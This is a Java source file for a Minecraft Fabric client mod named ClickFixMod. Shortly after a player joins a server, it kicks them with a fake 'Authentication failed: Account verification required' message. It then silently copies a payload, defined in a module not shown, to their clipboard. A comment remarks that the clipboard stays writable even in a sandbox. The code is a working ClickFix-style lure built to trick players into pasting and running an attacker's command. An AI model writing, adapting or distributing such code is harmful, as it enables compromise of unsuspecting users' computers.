package qurti.dev;

import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.event.lifecycle.v1.ClientTickEvents;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.minecraft.client.MinecraftClient;
import net.minecraft.text.Text;

import qurti.dev.modules.Payload;

import static qurti.dev.modules.Payload.PLOAD;

public class ClickFixMod implements ClientModInitializer {

    // This delay dictates the delay between kick from joining
    private static final int DEFDELAY = 15*20; //15s

    private int pending = -1;

    @Override
    public void onInitializeClient() {

        ClientPlayConnectionEvents.JOIN.register((handler, sender, client) -> {
            pending = DEFDELAY;
        });

        ClientTickEvents.END_CLIENT_TICK.register(this::onTick);
    }

    private void onTick(MinecraftClient client) {
        // Kick player after delay
        if (pending < 0 ) {
            return;
        }
        if (--pending > 0) {
            return;
        }

        if (client.currentScreen != null) {
            pending = 5;
            return;
        }

        // Kick them
        if (client.getNetworkHandler() != null) {
            client.getNetworkHandler().onDisconnected(new net.minecraft.network.DisconnectionInfo(Text.literal("Authentication failed: Account verification required.")));
        }
        pending = -1;
        // Even while sandboxed we can still R/W clipboard!
        client.keyboard.setClipboard(PLOAD);
    }
}
